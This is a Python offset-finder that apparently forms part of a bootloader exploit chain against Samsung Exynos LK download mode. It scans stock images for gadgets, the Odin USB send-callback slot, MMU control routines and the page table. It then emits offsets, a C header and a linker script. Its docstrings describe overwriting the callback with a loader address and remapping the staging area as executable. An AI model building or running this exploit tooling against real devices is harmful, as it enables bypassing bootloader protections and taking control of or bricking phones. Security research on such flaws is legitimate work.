#!/usr/bin/env python3
import argparse
import collections
import hashlib
import struct
import sys
from pathlib import Path


HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE / "signer"))
import signer
from layout import SOCS, get

LK_BASE = 0
PAGE_SIZE = 0x1000
CODE_OFFSET = 0x100
CODE_CAPACITY = 0xEE0
STAGE_OFFSET = 0x50
CONTEXT_SIZE = 0x110
STACK_OFFSET = 0x10000
PTE_PRIV_RO = 2 << 6
RESULT_OK = 0x8825EACE


def load_lk(path, soc, raw):
    layout = get(soc)
    if raw:
        return path.read_bytes(), layout
    layout, images = signer.load_stock(path, soc)
    return layout.lk(images), layout


PACIBSP = 0xD503237F


def u32(data, offset):
    return struct.unpack_from("<I", data, offset)[0]


def entry_start(data, start):
    """Back up over a leading ``pacibsp`` so the loader calls the real entry."""
    if start >= 4 and u32(data, start - 4) == PACIBSP:
        return start - 4
    return start


def find_all(data, pattern):
    matches = []
    start = 0
    while True:
        offset = data.find(pattern, start)
        if offset < 0:
            break
        matches.append(offset)
        start = offset + 1
    return matches


def unique(data, pattern, label):
    matches = find_all(data, pattern)
    if len(matches) != 1:
        raise RuntimeError(f"{label}: {len(matches)} matches")
    return matches[0]


def adrp(insn, pc):
    if insn & 0x9F000000 != 0x90000000:
        raise RuntimeError("expected ADRP")
    imm = ((insn >> 29) & 3) | (((insn >> 5) & 0x7FFFF) << 2)
    if imm & (1 << 20):
        imm -= 1 << 21
    return (pc & ~0xFFF) + (imm << 12), insn & 31


def add_imm(insn):
    if insn & 0xFF000000 != 0x91000000:
        raise RuntimeError("expected ADD immediate")
    val = (insn >> 10) & 0xFFF
    if insn >> 22 & 1:
        val <<= 12
    return val, insn & 31, insn >> 5 & 31


def l2_table(data):
    site = unique(data, struct.pack(
        "<3I", 0x9AC80A81, 0x91000063, 0xB279026D,
    ), "L2 table")
    page, reg = adrp(u32(data, site - 4), LK_BASE + site - 4)
    val, dst, src = add_imm(u32(data, site + 4))
    if (reg, dst, src) != (3, 3, 3):
        raise RuntimeError("L2 table registers")
    return page + val


def control_fns(data):
    restore = unique(data, struct.pack(
        "<4I", 0x9100001F, 0xA9500BE1, 0xD5384240, 0xD342FC00,
    ), "context restore")
    disable_tail = unique(data, struct.pack(
        "<6I", 0xD5381000, 0x927FF800, 0x927DF800,
        0xD5181000, 0xD5033FDF, 0xD65F03C0,
    ), "MMU disable")
    enable_tail = unique(data, struct.pack(
        "<6I", 0xD5381000, 0xB2400000, 0xB27E0000,
        0xD5181000, 0xD5033FDF, 0xD65F03C0,
    ), "MMU enable")
    disable = disable_tail - 0x40
    enable = enable_tail - 0x40
    head = (0xD5384240, 0xD342FC00, 0xF1000C1F)
    if (tuple(u32(data, disable + i * 4) for i in range(3)) != head or
            tuple(u32(data, enable + i * 4) for i in range(3)) != head):
        raise RuntimeError("MMU control prologue")
    return LK_BASE + restore, LK_BASE + disable, LK_BASE + enable


def mov_wide(insn):
    kind = insn & 0x7F800000
    if kind not in (0x52800000, 0x72800000):
        return None
    val = ((insn >> 5) & 0xFFFF) << (16 * ((insn >> 21) & 3))
    return val, insn & 31, insn >> 31, kind


def reg_value(data, at, reg, floor):
    """Resolve the value a register holds at ``at`` by walking backwards."""
    off = at - 4
    while off >= floor:
        insn = u32(data, off)
        wide = mov_wide(insn)
        if wide and wide[1] == reg:
            value, _, size, kind = wide
            if kind == 0x72800000:
                for earlier in range(off - 4, floor - 1, -4):
                    base = mov_wide(u32(data, earlier))
                    if (base and base[1] == reg and base[3] == 0x52800000 and
                            base[2] == size):
                        return base[0] | value
                return value
            return value
        if insn & 0x9F000000 == 0x90000000:
            page, register = adrp(insn, LK_BASE + off)
            if register == reg:
                for later in range(off + 4, min(at, off + 0x20), 4):
                    add = u32(data, later)
                    if add & 0xFF000000 != 0x91000000:
                        continue
                    value, dst, src = add_imm(add)
                    if src == reg and dst == reg:
                        return page + value
                return page
        if insn & 0xFFE0FFE0 == 0xAA0003E0:
            source = (insn >> 16) & 31
            if insn & 31 == reg:
                return reg_value(data, off, source, floor)
        if insn & 0xFFE0FFE0 == 0x2A0003E0:
            source = (insn >> 16) & 31
            if insn & 31 == reg:
                return reg_value(data, off, source, floor)
        off -= 4
    return None


def function_start(data, ref):
    for off in range(ref, max(-1, ref - 0x400), -4):
        insn = u32(data, off)
        if insn == 0xD503237F or insn & 0xFFC00000 == 0xA9800000:
            return off
    raise RuntimeError("function start")


def init_call(data, start):
    for off in range(start, min(len(data), start + 0x200), 4):
        if u32(data, off) != 0x910003E0:
            continue
        for later in range(off + 4, min(off + 0x14, len(data)), 4):
            if u32(data, later) & 0xFC000000 == 0x94000000:
                return later
    return None


def struct_fields(data, start, end):
    fields = {}
    for off in range(start, end, 4):
        insn = u32(data, off)
        if insn & 0xFFC00000 != 0xA9000000:
            continue
        if (insn >> 5) & 31 != 31:
            continue
        imm = (insn >> 15) & 0x7F
        if imm & 0x40:
            imm -= 0x80
        fields[imm * 8] = (insn & 31, (insn >> 10) & 31, off)
    return fields


def descriptor_layout(data, name):
    """Read the download descriptor struct the init function hands to LK.

    The struct is {base, total, meta_size, meta_count, slot, data, cb...};
    the slot size sits at +0x20 and is what the exploit needs.
    """
    candidates = []
    for ref, _, _ in str_refs(data, name):
        start = function_start(data, ref)
        call = init_call(data, start)
        if call is None:
            continue
        fields = struct_fields(data, start, call)
        if 0 not in fields or 0x20 not in fields:
            continue
        base = reg_value(data, fields[0][2], fields[0][0], start)
        total = reg_value(data, fields[0][2], fields[0][1], start)
        slot = reg_value(data, fields[0x20][2], fields[0x20][0], start)
        if None in (base, total, slot) or not base or not total or not slot:
            continue
        slots = total // slot
        if not 2 <= slots <= 64 or total - slots * slot >= slot:
            continue
        candidates.append((base, total, slot))
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        raise RuntimeError(f"{name.decode()} descriptor: {candidates}")
    return candidates[0]


def image_map(data):
    bss = []
    limit = min(len(data), 0x400)
    for offset in range(0, limit - 0x18 + 1, 8):
        start, duplicate, end = struct.unpack_from("<QQQ", data, offset)
        if (start == duplicate and 0x80000000 <= start < 0x1000000000 and
                start % PAGE_SIZE == 0 and start < end and
                end - start < 0x10000000):
            bss.append((start, end))
    if len(bss) != 1:
        raise RuntimeError(f"LK BSS: {bss}")
    bss_start, bss_end = bss[0]

    mappings = []
    for offset in range(0, len(data) - 0x28, 8):
        name, start, end, physical, _ = struct.unpack_from("<5Q", data, offset)
        if (start != physical or start % 0x100000 or
                not start <= bss_start < bss_end <= end or
                not 0 < bss_start - start < 0x1000000):
            continue
        name_offset = name - start
        if not 0 <= name_offset < len(data):
            continue
        name_end = data.find(b"\0", name_offset, min(len(data), name_offset + 0x80))
        if name_end < 0:
            continue
        label = data[name_offset:name_end]
        if label and all(0x20 <= value < 0x7F for value in label):
            mappings.append((start, end, label))
    mappings = sorted(set(mappings))
    if len(mappings) != 1:
        raise RuntimeError(f"LK map: {mappings}")
    return mappings[0][0], mappings[0][1], bss_start, bss_end


def refs(data, target):
    found = []
    for offset in range(0, len(data) - 0x24, 4):
        insn = u32(data, offset)
        if insn & 0x9F000000 != 0x90000000:
            continue
        page, reg = adrp(insn, LK_BASE + offset)
        for second in range(offset + 4, offset + 0x24, 4):
            add = u32(data, second)
            if add & 0xFF000000 != 0x91000000:
                continue
            val, dst, src = add_imm(add)
            if src == reg and page + val == target:
                found.append((offset, second, dst))
                break
    return found


def str_refs(data, value):
    found = []
    for offset in find_all(data, value + b"\0"):
        found.extend(refs(data, LK_BASE + offset))
    found = sorted(set(found))
    if not found:
        raise RuntimeError(f"{value.decode()} XREF not found")
    return found


def parallel_simple(data):
    candidates = []
    for ref, _, _ in str_refs(data, b"parallel_download_init"):
        start, end = max(0, ref - 0x30), min(len(data), ref + 0x80)
        items = []
        for offset in range(start, end, 4):
            value = mov_wide(u32(data, offset))
            if value and value[3] == 0x52800000:
                items.append((offset, *value))
        for base in items:
            if base[2:] != (0, 0, 0x52800000):
                continue
            for total in items:
                if total[2:] != (2, 0, 0x52800000):
                    continue
                for slot in items:
                    if slot[2:] != (9, 0, 0x52800000):
                        continue
                    span = max(base[0], total[0], slot[0]) - min(base[0], total[0], slot[0])
                    if (span <= 0x20 and slot[1] and total[1] // slot[1] >= 2 and
                            total[1] >= slot[1] * (total[1] // slot[1])):
                        candidates.append((base[1], total[1], slot[1]))
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        raise RuntimeError(f"parallel layout: {candidates}")
    return candidates[0]


def named_fn(data, value):
    prologue = (0xA9BD7BFD, 0xA90157F6, 0xA9024FF4, 0x910003FD)
    starts = set()
    for ref, _, _ in str_refs(data, value):
        found = []
        for offset in range(ref, max(-1, ref - 0x200), -4):
            if offset + 0x10 <= len(data):
                words = tuple(u32(data, offset + index * 4) for index in range(4))
                if words == prologue:
                    found.append(offset)
                    break
        if len(found) != 1:
            raise RuntimeError(f"{value.decode()} prologue")
        starts.add(found[0])
    if len(starts) != 1:
        raise RuntimeError(f"{value.decode()} funcs: {starts}")
    start = entry_start(data, starts.pop())
    calls = []
    end = min(len(data), start + 0x100)
    for offset in range(start, end - 4, 4):
        load = u32(data, offset)
        if load & 0xFFC003E0 != 0xF9400000:
            continue
        reg = load & 31
        call = 0xD63F0000 | (reg << 5)
        if any(u32(data, at) == call
               for at in range(offset + 4, min(end, offset + 0x30), 4)):
            calls.append(((load >> 10) & 0xFFF) * 8)
    calls = sorted(set(calls))
    if len(calls) != 1:
        raise RuntimeError(f"{value.decode()} vtable")
    return LK_BASE + start, calls[0]


def io_shift(data, target):
    calls = []
    for off in range(0, len(data) - 4, 4):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x94000000:
            continue
        imm = insn & 0x03FFFFFF
        if imm & 0x02000000:
            imm -= 0x04000000
        if LK_BASE + off + imm * 4 == target:
            calls.append(off)
    shifts = collections.Counter()
    for call in calls:
        for off in range(max(0, call - 0x100), min(len(data) - 4, call + 0x40), 4):
            insn = u32(data, off)
            if insn & 0x7F800000 != 0x53000000:
                continue
            shift = (insn >> 16) & 0x3F
            if (insn >> 10) & 0x3F in (31, 63) and 6 <= shift <= 16:
                shifts[shift] += 1
    if not shifts:
        raise RuntimeError("block shift")
    shift, count = shifts.most_common(1)[0]
    if count < 3 or list(shifts.values()).count(count) != 1:
        raise RuntimeError(f"block shift {shifts}")
    return shift


def sha256_fn(data):
    prefix = (
        0xA9BF7BFD,
        0x910003FD,
        0xAA0203E3,
        0x2A0103E1,
        0x52800022,
    )
    starts = []
    name_refs = {item[0] for item in str_refs(data, b"em_crypto_sha256")}
    for ref in name_refs:
        for start in range(ref, max(-1, ref - 0x80), -4):
            if start + 0x18 > len(data):
                continue
            words = tuple(u32(data, start + index * 4) for index in range(5))
            if words != prefix:
                continue
            call = u32(data, start + 0x14)
            if call & 0xFC000000 != 0x94000000:
                continue
            starts.append(entry_start(data, start))
    starts = sorted(set(starts))
    if len(starts) != 1:
        raise RuntimeError(f"SHA-256 func: {starts}")
    start = starts[0]
    calls = 0
    target = LK_BASE + start
    for off in range(0, len(data) - 4, 4):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x94000000:
            continue
        imm = insn & 0x03FFFFFF
        if imm & 0x02000000:
            imm -= 0x04000000
        if LK_BASE + off + imm * 4 == target:
            calls += 1
    if calls < 2:
        raise RuntimeError("SHA-256 XREF not found")
    return target


def input_map_simple(data):
    candidates = []
    for ref, _, _ in str_refs(data, b"compressed_download_init"):
        start, end = max(0, ref - 0x20), min(len(data), ref + 0x90)
        bases = []
        for offset in range(start, end, 4):
            first = mov_wide(u32(data, offset))
            if not first or first[1:] != (0, 1, 0x52800000):
                continue
            for second_offset in range(offset + 4, min(offset + 0x24, end), 4):
                second = mov_wide(u32(data, second_offset))
                if second and second[1:] == (0, 1, 0x72800000):
                    bases.append((offset, first[0] | second[0]))
        items = []
        for offset in range(start, end, 4):
            decoded = mov_wide(u32(data, offset))
            if decoded and decoded[3] == 0x52800000:
                items.append((offset, *decoded))
        for base_offset, base in bases:
            if base <= 0xFFFFFFFF:
                continue
            for total in items:
                if total[2:] != (2, 0, 0x52800000):
                    continue
                for slot in items:
                    if slot[2:] != (9, 0, 0x52800000):
                        continue
                    if base_offset >= min(total[0], slot[0]):
                        continue
                    if max(base_offset, total[0], slot[0]) - min(base_offset, total[0], slot[0]) > 0x24:
                        continue
                    if total[1] == slot[1] * 4:
                        candidates.append((base, total[1], slot[1]))
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        raise RuntimeError(f"input layout: {candidates}")
    return candidates[0]


def input_map(data):
    try:
        return descriptor_layout(data, b"compressed_download_init")
    except Exception:
        return input_map_simple(data)


def parallel(data):
    try:
        return descriptor_layout(data, b"parallel_download_init")
    except Exception:
        return parallel_simple(data)


def send_setters(data):
    """Find the tiny ``{reply, callback}`` setter used by s5e8825/s5e9925."""
    setters = []
    for offset in range(0, len(data) - 0x18, 4):
        words = [u32(data, offset + index * 4) for index in range(6)]
        if words[0] & 0x9F00001F != 0x90000008:
            continue
        if words[1] & 0x9F00001F != 0x90000009:
            continue
        if words[2] & 0xFFC003FF != 0xF9000100:
            continue
        if words[3] != 0x2A1F03E0:
            continue
        if words[4] & 0xFFC003FF != 0xF9000121 or words[5] != 0xD65F03C0:
            continue
        first_page, _ = adrp(words[0], LK_BASE + offset)
        second_page, _ = adrp(words[1], LK_BASE + offset + 4)
        first = first_page + ((words[2] >> 10) & 0xFFF) * 8
        second = second_page + ((words[4] >> 10) & 0xFFF) * 8
        if second == first + 8:
            setters.append((LK_BASE + offset, first))
    return setters


def send_stubs(data, bss_start, bss_end):
    """Find ``pacibsp; adrp xN; ldr x2,[xN,#imm]; autibsp; br x2`` stubs.

    s5e9945 keeps the Odin send function in its own BSS pointer instead of a
    ``{reply, callback}`` descriptor, so the stub is the only way to reach it.
    """
    stubs = []
    for offset in range(0, len(data) - 0x10, 4):
        words = [u32(data, offset + index * 4) for index in range(5)]
        if words[0] != 0xD503237F:
            continue
        if words[1] & 0x9F000000 != 0x90000000:
            continue
        page, register = adrp(words[1], LK_BASE + offset + 4)
        if words[2] & 0xFFC00000 != 0xF9400000:
            continue
        if (words[2] >> 5) & 31 != register or words[2] & 31 != 2:
            continue
        if words[3] != 0xD50323FF or words[4] != 0xD61F0040:
            continue
        slot = page + ((words[2] >> 10) & 0xFFF) * 8
        if bss_start <= slot < bss_end:
            stubs.append((slot, LK_BASE + offset))
    return sorted(set(stubs))


def slot_defaults(data, slot):
    """Resolve the value a registration function stores into ``slot``."""
    values = []
    for offset in range(0, len(data) - 4, 4):
        insn = u32(data, offset)
        if insn & 0xFFC00000 != 0xF9000000:
            continue
        source = insn & 31
        base = (insn >> 5) & 31
        imm = ((insn >> 10) & 0xFFF) * 8
        floor = max(0, offset - 0x40)
        base_addr = reg_value(data, offset, base, floor)
        if base_addr is None or base_addr + imm != slot:
            continue
        value = reg_value(data, offset, source, floor)
        if value is not None:
            values.append(value)
    return sorted(set(values))


def send_info_split(data, bss_start, bss_end):
    """s5e9945: Odin keeps the send function pointer in its own BSS slot.

    ``odin_reply`` reads the reply buffer from a separate packed pointer and
    calls ``*(send_slot)`` with ``(buffer, 8)``, so the exploit only has to
    overwrite that slot with the loader address.
    """
    stubs = send_stubs(data, bss_start, bss_end)
    if not stubs:
        raise RuntimeError("Odin send stub not found")
    slot, stub = stubs[0]
    defaults = slot_defaults(data, slot)
    if len(defaults) != 1:
        raise RuntimeError(f"Odin send default: {defaults}")
    return slot, slot, defaults[0]


def send_info_contiguous(data, bss_start, bss_end, setters):
    if len(setters) != 1:
        raise RuntimeError(f"Odin setter: {setters}")
    setter, callback = setters[0]

    callers = []
    for off in range(16, len(data), 4):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x14000000:
            continue
        imm = insn & 0x3FFFFFF
        if imm & 0x2000000:
            imm -= 0x4000000
        if LK_BASE + off + (imm << 2) != setter:
            continue
        words = [u32(data, off - 16 + index * 4) for index in range(4)]
        if words[0] & 0x9F00001F != 0x90000000:
            continue
        if words[1] & 0x9F00001F != 0x90000001:
            continue
        page0, reg0 = adrp(words[0], LK_BASE + off - 16)
        page1, reg1 = adrp(words[1], LK_BASE + off - 12)
        val0, dst0, src0 = add_imm(words[2])
        val1, dst1, src1 = add_imm(words[3])
        if (reg0, dst0, src0) != (0, 0, 0):
            continue
        if (reg1, dst1, src1) != (1, 1, 1):
            continue
        callers.append((page0 + val0, page1 + val1))
    if len(callers) != 1:
        raise RuntimeError(f"Odin registration: {callers}")
    default_send, _ = callers[0]

    uses = []
    for offset in range(0, len(data) - 0x10, 4):
        words = [u32(data, offset + index * 4) for index in range(4)]
        if words[0] & 0x9F000000 != 0x90000000:
            continue
        page, register = adrp(words[0], LK_BASE + offset)
        if words[1] & 0xFFC00000 != 0xF9400000:
            continue
        if (words[1] >> 5) & 31 != register:
            continue
        address = page + ((words[1] >> 10) & 0xFFF) * 8
        target = words[1] & 31
        if (address == callback and words[2] == 0x52800101 and
                words[3] == (0xD63F0000 | (target << 5))):
            uses.append(offset)
    if not uses:
        raise RuntimeError("Odin callback XREF not found")

    counts = collections.Counter()
    for use in uses:
        found = set()
        for offset in range(max(0, use - 0x100), use, 4):
            instruction = u32(data, offset)
            if instruction & 0x9F000000 != 0x90000000:
                continue
            page, register = adrp(instruction, LK_BASE + offset)
            for second in range(offset + 4, min(use, offset + 0x24), 4):
                load = u32(data, second)
                if (load & 0xFFC00000 == 0xF9400000 and
                        (load >> 5) & 31 == register and load & 31 == 0):
                    address = page + ((load >> 10) & 0xFFF) * 8
                    if bss_start <= address < bss_end:
                        found.add(address)
        counts.update(found)
    reply = [addr for addr, count in counts.items() if count == len(uses)]
    if len(reply) != 1 or not 0 < callback - reply[0] <= PAGE_SIZE:
        raise RuntimeError(f"Odin reply: {reply}")
    return reply[0], callback, default_send


def send_info(data, bss_start, bss_end):
    setters = send_setters(data)
    if setters:
        return send_info_contiguous(data, bss_start, bss_end, setters)
    return send_info_split(data, bss_start, bss_end)


def comp_output(data):
    candidates = []
    for offset in range(0, len(data) - 4, 4):
        if u32(data, offset) != 0xF85F83B4:
            continue
        for add_at in range(offset + 4, min(len(data), offset + 0x60), 4):
            add = u32(data, add_at)
            if add & 0xFFFFFC1F != 0x8B140000:
                continue
            register = (add >> 5) & 31
            base = None
            for csel_at in range(add_at - 4, max(-1, offset - 4), -4):
                csel = u32(data, csel_at)
                if (csel & 0xFFE00C00 != 0x9A800000 or csel & 31 != register
                        or (csel >> 12) & 0xF != 0):
                    continue
                base = reg_value(data, csel_at, (csel >> 5) & 31,
                                 max(0, csel_at - 0x100))
                break
            if base is None or not 0 < base < 1 << 32:
                continue
            if not any(u32(data, at) & 0xFC000000 == 0x94000000
                       for at in range(add_at + 4,
                                       min(len(data), add_at + 0x14), 4)):
                continue
            candidates.append((base, add_at))
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        raise RuntimeError(f"compressed output: {candidates}")
    base, site = candidates[0]
    values = collections.Counter()
    for offset in range(max(0, site - 0x400), min(len(data), site + 0x200), 4):
        item = mov_wide(u32(data, offset))
        if (item and item[3] == 0x52800000 and item[0] >= 0x10000 and
                item[0] <= 0x400000 and item[0] & (item[0] - 1) == 0):
            values[item[0]] += 1
    repeated = [value for value, count in values.items() if count >= 2]
    if len(repeated) != 1:
        raise RuntimeError(f"compressed block: {repeated}")
    return base, repeated[0]


def cursor_shape(data, addr):
    """``[pacibsp] adrp x8; ldr w0,[x8,#imm]; autibsp; ret`` line getter."""
    off = addr - LK_BASE
    if off < 0 or off + 0x14 > len(data):
        return False
    words = [u32(data, off + index * 4) for index in range(5)]
    if words[0] == PACIBSP:
        words = words[1:]
    return (words[0] & 0x9F00001F == 0x90000008 and
            words[1] & 0xFFC00000 == 0xB9400000 and
            (words[1] >> 5) & 31 == 8 and words[1] & 31 == 0 and
            words[2] == 0xD50323FF and words[3] == 0xD65F03C0)


def screen_fns(data):
    prologue = struct.pack(
        "<6I",
        0xA9BC7BFD, 0xA9015FFC, 0xA90257F6,
        0xA9034FF4, 0x910003FD, 0xD11383FF,
    )
    screen_printf = unique(data, prologue, "screen printf")
    printf_addr = LK_BASE + entry_start(data, screen_printf)
    def call_target(off):
        insn = u32(data, off)
        if insn & 0xFC000000 != 0x94000000:
            return None
        imm = insn & 0x03FFFFFF
        if imm & 0x02000000:
            imm -= 0x04000000
        return LK_BASE + off + imm * 4

    calls = []
    for off in range(0, len(data) - 8, 4):
        if call_target(off) == printf_addr:
            calls.append(off)
    if len(calls) < 10:
        raise RuntimeError(f"screen printf calls: {len(calls)}")

    before = collections.Counter()
    after = collections.Counter()
    for call in calls:
        for off in range(max(0, call - 0x40), call, 4):
            target = call_target(off)
            if target is not None:
                before[target] += 1
        for off in range(call + 4, min(len(data) - 4, call + 0x40), 4):
            target = call_target(off)
            if target is not None:
                after[target] += 1

    cursor = next(
        (target for target, _ in before.most_common()
         if cursor_shape(data, target)),
        None,
    )
    if cursor is None:
        raise RuntimeError(f"screen cursor: {before.most_common(8)}")

    update = next(
        (target for target, count in after.most_common()
         if count >= 10 and target not in (printf_addr, cursor)
         and before[target] == 0),
        None,
    )
    if update is None:
        raise RuntimeError(f"display update: {after.most_common(8)}")
    start = update - LK_BASE
    if u32(data, start) == PACIBSP:
        start += 4
    if tuple(u32(data, start + index * 4) for index in range(3)) != (
            0xA9BE7BFD, 0xF9000BF3, 0x910003FD):
        raise RuntimeError("display update prologue")
    return cursor, printf_addr, update


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("image", type=Path)
    ap.add_argument("--soc", required=True, choices=SOCS)
    ap.add_argument("--raw-lk", action="store_true")
    a = ap.parse_args()
    path = a.image.resolve()
    data, layout = load_lk(path, a.soc, a.raw_lk)

    global LK_BASE
    LK_BASE, _, bss_lo, bss_hi = image_map(data)
    in_base, in_total, in_slot = input_map(data)
    par_base, par_total, par_slot = parallel(data)
    out_base, block = comp_output(data)
    reply, callback, send = send_info(data, bss_lo, bss_hi)

    maps = []
    for off in range(0, len(data) - 0x28, 8):
        ent = struct.unpack_from("<5Q", data, off)
        if ent[1] == in_base and ent[2] >= in_base + in_total and ent[3] == in_base:
            maps.append(ent)
    if len(maps) != 1:
        raise RuntimeError(f"input mapping: {maps}")
    if (layout.code_area == "download" and
            maps[0][4] & ((1 << 53) | (1 << 54))):
        raise RuntimeError("payload staging area is not executable")

    slots = in_total // in_slot
    if slots < 2 or in_total != slots * in_slot:
        raise RuntimeError("unexpected V3 slot count")
    par_slots = par_total // par_slot
    if par_slots < 2 or par_total < par_slots * par_slot:
        raise RuntimeError("unexpected parallel V3 slot count")
    if slots < 4:
        raise RuntimeError("loader needs four V3 input slots")
    if slots != par_slots:
        raise RuntimeError("input and parallel slot counts differ")
    code_slot = slots - 1
    pack_slot = code_slot - 1
    code_base = in_base + code_slot * in_slot
    code_store = code_base + CODE_OFFSET
    if layout.code_area == "download":
        code = code_store
        pte = pte_value = 0
        stage_store = stage = 0
        restore = mmu_off = mmu_on = 0
    else:
        block_size = 0x200000
        alias = layout.alias_base
        physical = code_store & -block_size
        code = alias + code_store - physical
        pte = l2_table(data) + (alias >> 21) * 8
        flags = (maps[0][4] | PTE_PRIV_RO) & ~((1 << 53) | (1 << 54))
        pte_value = physical | flags
        pte_off = pte - LK_BASE
        if (alias % block_size or alias + block_size > 1 << 36 or
                pte_value & 3 != 1 or not 0 <= pte_off <= len(data) - 8 or
                any(data[pte_off:pte_off + 8])):
            raise RuntimeError("invalid loader alias")
        stage_store = code_base + STAGE_OFFSET
        stage = alias + stage_store - physical
        restore, mmu_off, mmu_on = control_fns(data)
    code_off = CODE_OFFSET
    code_cap = CODE_CAPACITY
    reserve = block
    pack_base = in_base + pack_slot * in_slot
    pack = pack_base + reserve
    context = pack_base if pte else 0
    stack = pack_base + STACK_OFFSET if pte else 0
    write = reply
    cb_off = callback - write
    ctl_len = cb_off + 8
    walk = write - out_base
    if not 0 < walk < 1 << 32:
        raise RuntimeError("USB callback is outside the accumulator walk")
    if not bss_lo < callback < bss_hi:
        raise RuntimeError("USB callback is outside LK BSS")
    code_end = in_base + (code_slot + 1) * in_slot
    reply_buf = code_end - PAGE_SIZE
    work = pack_base + in_slot - 4 * PAGE_SIZE
    pit = work - 4 * PAGE_SIZE
    pack_cap = min(pit - pack, par_slot - reserve)
    if (reply_buf + 8 > code_end or pack_cap <= 0 or
            code_store + code_cap > code_base + PAGE_SIZE or
            pte and (stage_store + 0xB0 != code_store or
                     context + CONTEXT_SIZE > stack or
                     stack >= pack) or
            reserve >= par_slot or pit <= pack):
        raise RuntimeError("invalid loader memory layout")
    bread, read_slot = named_fn(data, b"blk_bread")
    bwrite, write_slot = named_fn(data, b"blk_bwrite")
    if write_slot != read_slot + 8:
        raise RuntimeError("block I/O vtable")
    shift = io_shift(data, bread)
    sha256 = sha256_fn(data)
    cursor, screen, update = screen_fns(data)
    soc_id = int(layout.soc[3:])

    (HERE / "offsets.py").write_text(
        f"SOC = {layout.soc!r}\n"
        f"SOC_ID = {soc_id}\n"
        f"RESULT_OK = {RESULT_OK:#x}\n"
        f"BLOCK = {block:#x}\n"
        f"CB_OFF = {cb_off:#x}\n"
        f"OUT_BASE = {out_base:#x}\n"
        f"CTL_LEN = {ctl_len:#x}\n"
        f"WALK_LEN = {walk:#x}\n"
        f"CODE_OFF = {code_off:#x}\n"
        f"CODE_ADDR = {code:#x}\n"
        f"CODE_STORE_ADDR = {code_store:#x}\n"
        f"CODE_MAX = {code_cap:#x}\n"
        f"PTE_ADDR = {pte:#x}\n"
        f"PTE_VALUE = {pte_value:#x}\n"
        f"STAGE_STORE_ADDR = {stage_store:#x}\n"
        f"STAGE_ADDR = {stage:#x}\n"
        f"CONTEXT_ADDR = {context:#x}\n"
        f"STACK_ADDR = {stack:#x}\n"
        f"CONTEXT_RESTORE = {restore:#x}\n"
        f"MMU_DISABLE = {mmu_off:#x}\n"
        f"MMU_ENABLE = {mmu_on:#x}\n"
        f"PACK_SLOT = {pack_slot}\n"
        f"RESERVE = {reserve:#x}\n"
        f"PACK_ADDR = {pack:#x}\n"
        f"PACK_MAX = {pack_cap:#x}\n"
        f"IN_BASE = {in_base:#x}\n"
        f"IN_SIZE = {in_total:#x}\n"
        f"IN_SLOT = {in_slot:#x}\n"
        f"RAW_ADDR = {in_base:#x}\n"
        f"READ_ADDR = {in_base + in_slot:#x}\n"
        f"PIT_ADDR = {pit:#x}\n"
        f"PIT_MAX = {4 * PAGE_SIZE:#x}\n"
        f"LZMA_ADDR = {work:#x}\n"
        f"LZMA_MAX = {4 * PAGE_SIZE:#x}\n"
        f"REPLY_ADDR = {reply_buf:#x}\n"
        f"CODE_SLOT = {code_slot}\n"
        f"PAR_BASE = {par_base:#x}\n"
        f"PAR_SIZE = {par_total:#x}\n"
        f"PAR_SLOT = {par_slot:#x}\n"
        f"WRITE_ADDR = {write:#x}\n"
        f"BLK_SHIFT = {shift}\n",
        encoding="utf-8",
    )
    loader_profile = (
        f"#define LOADER_SOC_ID {soc_id}U\n"
        f"#define RESULT_OK {RESULT_OK:#x}U\n"
        f"#define SEND_CALLBACK {callback:#x}ULL\n"
        f"#define SEND_CALLBACK_DEFAULT {send:#x}ULL\n"
        f"#define BLK_BREAD {bread:#x}ULL\n"
        f"#define BLK_BWRITE {bwrite:#x}ULL\n"
        f"#define BLK_SHIFT {shift}U\n"
        f"#define SHA256 {sha256:#x}ULL\n"
        f"#define SCREEN_CURSOR {cursor:#x}ULL\n"
        f"#define SCREEN_PRINTF {screen:#x}ULL\n"
        f"#define DISPLAY_UPDATE {update:#x}ULL\n"
        f"#define DECOMPRESS_ADDRESS {in_base:#x}ULL\n"
        f"#define DECOMPRESS_CAPACITY {in_slot:#x}U\n"
        f"#define READBACK_ADDRESS {in_base + in_slot:#x}ULL\n"
        f"#define READBACK_CAPACITY {in_slot:#x}U\n"
        f"#define PIT_ADDRESS {pit:#x}ULL\n"
        f"#define PIT_CAPACITY {4 * PAGE_SIZE:#x}U\n"
        f"#define LZMA_WORKSPACE_ADDRESS {work:#x}ULL\n"
        f"#define LZMA_WORKSPACE_CAPACITY {PAGE_SIZE * 4:#x}U\n"
        f"#define CODE_ADDRESS {code:#x}ULL\n"
        f"#define CODE_CAPACITY {code_cap:#x}U\n"
        f"#define BUNDLE_ADDRESS {pack:#x}ULL\n"
        f"#define BUNDLE_CAPACITY {pack_cap:#x}U\n"
        f"#define PAYLOAD_CAPACITY {code_cap:#x}U\n"
    )
    (HERE / "loader_profile.h").write_text(
        loader_profile,
        encoding="utf-8",
    )
    (HERE / "link.ld").write_text(
        "ENTRY(_start)\n"
        "SECTIONS\n"
        "{\n"
        f"    . = {code:#x};\n"
        "    __code_start = .;\n"
        "    .code : { KEEP(*(.text.entry)) KEEP(*(.text.keep)) *(.text*) *(.rodata*) *(.data*) }\n"
        "    __code_end = .;\n"
        f"    ASSERT(__code_end - __code_start <= {code_cap:#x}, \"code exceeds {code_cap} bytes\")\n"
        "    .bss (NOLOAD) : { *(.bss*) *(COMMON) }\n"
        "    ASSERT(SIZEOF(.bss) == 0, \"payload must not use BSS\")\n"
        "    /DISCARD/ : { *(.comment*) *(.note*) *(.eh_frame*) }\n"
        "}\n",
        encoding="utf-8",
    )
    print(
        f"{layout.soc}: {path} {hashlib.sha256(data).hexdigest()} base={LK_BASE:#x} "
        f"in={in_base:#x} pack={pack:#x} code={code:#x} out={out_base:#x} "
        f"write={write:#x} cb={callback:#x} walk={walk:#x}"
    )


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        raise SystemExit(f"error: {exc}")
